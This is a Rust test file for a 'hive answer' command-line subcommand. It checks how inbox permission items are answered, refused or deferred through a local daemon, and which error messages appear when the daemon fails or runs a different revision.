fn an_item_with_no_answer_is_shown_whole_and_nothing_is_sent() {
    let mut item = permission();
    let rows = "a\n".repeat(60) + "end";
    item.said.as_mut().expect("the item has words").question = given(&rows);
    let ran = run_as(At::Script(""), inbox(&item), &["answer", "3"], &took);
    assert_eq!((ran.code, ran.errors.as_str()), (Code::Done, ""));
    assert!(ran.output.contains("\n| end\n"), "{}", ran.output);
    assert_eq!(ran.sent, []);

    let ran = run_as(
        At::Script(""),
        inbox(&item),
        &["answer", "3", "--json"],
        &took,
    );
    let printed: Json = serde_json::from_str(&ran.output).expect("the item as JSON");
    assert_eq!(printed["item"]["item"], json!(ITEM));

    let words = &["answer", ITEM, "--yes"];
    let ran = run_as(At::Script(""), inbox(&item), words, &took);
    assert_eq!((ran.code, ran.sent.len()), (Code::Words, 0));
}

#[test]
fn an_answer_names_what_it_read_and_a_deferral_counts_from_the_reading() {
    let ran = run_as(
        At::Terminal("yes\n"),
        inbox(&taken(question(), 1)),
        &["answer", "3", "--option", "2"],
        &took,
    );
    assert_eq!(
        ran.sent,
        [(
            path("answer"),
            json!({"choice": 1, "text": null, "seen": EVENT})
        )]
    );
    let ran = run_as(
        At::Terminal("yes\n"),
        inbox(&permission()),
        &["answer", "3", "--defer", "2h"],
        &took,
    );
    assert_eq!(
        ran.output,
        format!(
            "Item 3 is put aside until 2030-01-07T10:00:00.000Z, recorded as the event {EVENT}.\n"
        )
    );
    assert_eq!(
        ran.sent,
        [(path("defer"), json!({"until": "2030-01-07T10:00:00.000Z"}))]
    );
}

/// An answered item takes another answer while its session may wait: the refusal goes with the event of the
/// answer in force, after the person read whose place it takes. What was given already is not sent a second
/// time, nor a yes to a call that takes none.
#[test]
fn an_answer_that_may_not_have_arrived_is_changed_and_never_given_twice() {
    let waiting = [
        Went::OnItsWay,
        Went::NotReached,
        Went::NeedsWords,
        Went::AnotherCall,
        Went::RuleOver,
        Went::Unknown,
    ];
    let given = |item: &InboxItemView, words: &[&str]| {
        run_as(At::Terminal("yes\n"), inbox(item), words, &took)
    };
    for went in waiting {
        let item = sent(permission(), 0, went.clone());
        let ran = given(&item, &["answer", "3", "no"]);
        assert_eq!(ran.code, Code::Done, "{went:?}: {}", ran.errors);
        let body = json!({"choice": 1, "text": null, "seen": EVENT});
        assert_eq!(ran.sent, [(path("answer"), body)], "{went:?}");
        let place = "This takes the place of the answer by the person with option 1.\n";
        assert!(ran.errors.contains(place), "{went:?}: {}", ran.errors);

        let ran = given(&item, &["answer", "3", "yes"]);
        assert_eq!((ran.code, ran.sent.len()), (Code::Failed, 0), "{went:?}");
        // A yes to a call that takes none is given by nobody any more: the person refuses the call.
        let takes_none = matches!(went, Went::NeedsWords | Went::AnotherCall);
        let already = "you gave this answer to item 3 already";
        let refuses = format!("hive answer {ITEM} no refuses it");
        let says = (ran.errors.contains(already), ran.errors.contains(&refuses));
        assert_eq!(says, (!takes_none, takes_none), "{went:?}: {}", ran.errors);

        let ran = given(&item, &["answer", "3", "--defer", "2h"]);
        assert_eq!((ran.code, ran.sent.len()), (Code::Done, 1), "{went:?}");
    }

    // The answer to give after a word of a later version nobody knows here.
    let later = sent(permission(), 0, Went::Other);
    let ran = given(&later, &["answer", "3", "no"]);
    assert_eq!((ran.code, ran.sent.len()), (Code::Failed, 0));
    let looks = "Item 3 was answered, and how far that came is not known to this build";
    assert!(ran.errors.contains(looks), "{}", ran.errors);

    // The yes of a rule that stands no more is not the person's: theirs goes in.
    let mut ruled = taken(permission(), 0);
    ruled.state = ItemState::Answered;
    ruled.answer.as_mut().expect("an answer").went = Some(Went::RuleOver);
    assert_eq!(given(&ruled, &["answer", "3", "yes"]).sent.len(), 1);

    // To another call than the one that was shown goes no yes at all, whoever gave the first.
    for (went, why) in [
        (Went::NeedsWords, "the call of item 3 asks a question"),
        (
            Went::AnotherCall,
            "the call that waits is not the one that item 3 shows",
        ),
    ] {
        ruled.answer.as_mut().expect("an answer").went = Some(went.clone());
        let ran = given(&ruled, &["answer", "3", "yes"]);
        assert_eq!((ran.code, ran.sent.len()), (Code::Failed, 0), "{why}");
        assert!(ran.errors.contains(why), "{}", ran.errors);
        let refuses = format!("hive answer {ITEM} no refuses it");
        assert!(ran.errors.contains(&refuses), "{}", ran.errors);
        assert_eq!(given(&ruled, &["answer", "3", "no"]).sent.len(), 1);
        // No answer that ended so is given again, so a refusal goes in also after one of the person.
        let refused = sent(permission(), 1, went);
        assert_eq!(given(&refused, &["answer", "3", "no"]).sent.len(), 1);
    }
}

#[test]
fn an_item_that_no_longer_waits_is_not_asked_about() {
    for (state, why) in [
        (ItemState::Answered, "no longer waits: it was answered."),
        (ItemState::Expired, "no longer waits: it expired."),
        (
            ItemState::Withdrawn,
            "no longer waits: what it asked about went away.",
        ),
        (
            ItemState::Other,
            "is in a state that this build does not know",
        ),
    ] {
        let mut item = permission();
        item.state = state;
        let ran = run_as(
            At::Terminal("yes\n"),
            inbox(&item),
            &["answer", ITEM, "yes"],
            &took,
        );
        assert_eq!((ran.code, ran.sent.len()), (Code::Failed, 0), "{state:?}");
        assert!(ran.errors.contains(why), "{state:?}: {}", ran.errors);
    }
}

#[test]
fn a_daemon_that_does_not_serve_the_inbox_has_no_item_to_answer() {
    let mut installation = fake::installation("UTC");
    let serves = installation["serves"].as_array_mut().expect("a list");
    serves.retain(|resource| resource != "inbox");
    let ran = run_as(
        At::Terminal("yes\n"),
        inbox(&permission()).with("/v1/installation", installation),
        &["answer", "3", "yes"],
        &took,
    );
    assert_eq!((ran.code, ran.sent.len()), (Code::Version, 0));
    assert!(
        ran.errors
            .contains("The numbers of hive inbox are places in its list of the sessions"),
        "{}",
        ran.errors
    );
}

#[test]
fn a_daemon_of_a_later_revision_is_said_before_the_item_is_shown() {
    let mut installation = fake::installation("UTC");
    installation["api"]["revision"] = json!(REVISION + 1);
    let ran = run_as(
        At::Terminal("yes\n"),
        inbox(&permission()).with("/v1/installation", installation),
        &["answer", "3", "yes"],
        &|| {
            Ok(Commanded::Other(Answered {
                status: 202,
                body: b"{}".to_vec(),
            }))
        },
    );
    assert_eq!(ran.code, Code::Version);
    assert!(
        ran.errors
            .starts_with("hive answer: The daemon speaks revision "),
        "{}",
        ran.errors
    );
}

fn problem(error: &str) -> Problem {
    serde_json::from_value(json!({
        "error": error, "message": "said by the test", "parameter": null, "cursor": null,
    }))
    .expect("a problem")
}

#[test]
fn what_the_daemon_did_not_take_says_why_and_whether_it_may_stand() {
    let other = |status: u16, error: &str| {
        Commanded::Other(Answered {
            status,
            body: serde_json::to_vec(&problem(error)).expect("a problem writes"),
        })
    };
    let may = format!(
        "hive answer: What was sent may be recorded all the same: hive answer {ITEM} shows how the item stands.\n"
    );
    let again = format!("hive answer: hive answer {ITEM} shows the item as it stands now.\n");
    /// What the daemon says to a command.
    type Says = Box<dyn Fn() -> io::Result<Commanded>>;
    let cases: Vec<(Says, Code, String)> = vec![
        (
            Box::new(|| Ok(Commanded::Conflict(problem("command_conflict")))),
            Code::Failed,
            format!(
                "hive answer: The daemon refused with 409 command_conflict: said by the test\n{again}"
            ),
        ),
        (
            Box::new(|| Ok(Commanded::Refused(problem("command_refused")))),
            Code::Failed,
            "hive answer: The daemon refused with 422 command_refused: said by the test\n"
                .to_owned(),
        ),
        (
            Box::new(move || Ok(other(404, "not_found"))),
            Code::NotThere,
            "hive answer: The daemon refused with 404 not_found: said by the test\n".to_owned(),
        ),
        (
            Box::new(move || Ok(other(501, "not_built"))),
            Code::Version,
            "hive answer: The daemon refused with 501 not_built: said by the test\n".to_owned(),
        ),
        (
            Box::new(move || Ok(other(500, "internal"))),
            Code::Failed,
            format!("hive answer: The daemon refused with 500 internal: said by the test\n{may}"),
        ),
        (
            Box::new(|| {
                Ok(Commanded::Other(Answered {
                    status: 200,
                    body: b"no problem".to_vec(),
                }))
            }),
            Code::Failed,
            format!("hive answer: The answer of inbox.answer does not read.\n{may}"),
        ),
        (
            Box::new(|| {
                let silent = Silent {
                    port: 43_210,
                    wait: WAIT,
                };
                Err(io::Error::new(io::ErrorKind::TimedOut, silent))
            }),
            Code::Failed,
            format!(
                "hive answer: The daemon at 127.0.0.1:43210 did not answer within 10 s.\n{may}"
            ),
        ),
        (
            Box::new(|| {
                let not = NotTheDaemon { port: 43_210 };
                Err(io::Error::new(io::ErrorKind::InvalidData, not))
            }),
            Code::NoDaemon,
            format!(
                "hive answer: The server at 127.0.0.1:43210 is not the daemon of this home: its answer does not carry the proof of api.json.\n{may}"
            ),
        ),
        (
            Box::new(|| {
                Err(io::Error::new(
                    io::ErrorKind::TimedOut,
                    NoPort { wait: WAIT },
                ))
            }),
            Code::NoDaemon,
            format!(
                "hive answer: The daemon of this home runs, and opened no port within 10 s.\n{may}"
            ),
        ),
        (
            Box::new(|| Err(io::Error::other("the pipe broke"))),
            Code::Failed,
            format!("hive answer: The daemon could not be asked: the pipe broke.\n{may}"),
        ),
    ];
    for (then, code, says) in cases {
        let ran = run_as(
            At::Script(""),
            inbox(&permission()),
            &["answer", ITEM, "yes", "--yes"],
            then.as_ref(),
        );
        assert_eq!((ran.code, ran.output.as_str()), (code, ""), "{says}");
        assert!(ran.errors.ends_with(&says), "{says}: {}", ran.errors);
        assert_eq!(ran.sent.len(), 1, "{says}");
    }

    // The command line writes the sentence of a missing daemon for every command, so its start alone is
    // held here, and that it names the command of the daemon.
    let ran = run_as(
        At::Script(""),
        inbox(&permission()),
        &["answer", ITEM, "yes", "--yes"],
        &|| {
            let nothing = NothingListens { port: 43_210 };
            Err(io::Error::new(io::ErrorKind::ConnectionRefused, nothing))
        },
    );
    assert_eq!((ran.code, ran.output.as_str()), (Code::NoDaemon, ""));
    let said = ran
        .errors
        .strip_suffix(&may)
        .and_then(|before| before.lines().last())
        .unwrap_or_else(|| panic!("{}", ran.errors));
    assert!(
        said.starts_with("hive answer: No daemon ") && said.contains(" hive daemon start"),
        "{}",
        ran.errors
    );
    assert_eq!(ran.sent.len(), 1);
}

#[test]
fn the_command_answers_an_item_and_puts_it_aside_over_the_socket() {
    let home = Home::new("cli").expect("a home of the test");
    let _api = mock("seed", home.folder());
    let (code, text, errors) = ran(&["answer", ITEM, "--option", "1", "--yes"], home.folder());
    assert_eq!(code, ExitCode::SUCCESS, "{errors}");
    assert!(
        text.starts_with("The answer to item 1 is recorded"),
        "{text}"
    );
    let (code, text, errors) = ran(&["answer", ITEM, "--defer", "30m", "--yes"], home.folder());
    assert_eq!(code, ExitCode::SUCCESS, "{errors}");
    assert!(text.starts_with("Item 1 is put aside until "), "{text}");
    let (code, text, errors) = ran(&["answer", "1"], home.folder());
    assert_eq!(code, ExitCode::SUCCESS, "{errors}");
    assert!(text.starts_with("Item 1: permission"), "{text}");
}

#[test]
fn the_command_says_what_it_cannot_answer() {
    let home = Home::new("cli").expect("a home of the test");
    let _api = mock("seed", home.folder());
    for (words, code, said) in [
        (
            &["answer", "99", "yes"][..],
            4,
            "hive answer: No item numbered 99 waits in the inbox.\n",
        ),
        (
            &["answer", "first", "yes"],
            2,
            "hive answer: first is neither the number of an item nor its id.\n",
        ),
        (
            &["answer", "+1", "yes"],
            2,
            "hive answer: +1 is neither the number of an item nor its id.\n",
        ),
        (
            &["answer", "1", "go", "ahead"],
            2,
            "hive answer: Item 1 asks for a permission: answer yes or no, or choose with --option.\n",
        ),
        (
            &["answer", "1", "--defer", "soon"],
            2,
            "hive answer: --defer takes a time in UTC such as 2026-12-06T10:30Z, or a wait such as 30m, 2h or 1d.\n",
        ),
        (
            &["answer", "1", "no", "--option", "1"],
            2,
            "hive answer: --option and <answer> clash: give one of them.\n",
        ),
    ] {
        let (got, text, errors) = ran(words, home.folder());
        assert_eq!(got, ExitCode::from(code), "{words:?}: {errors}");
        assert_eq!(text, "", "{words:?}");
        assert!(errors.starts_with(said), "{words:?}: {errors}");
    }
}
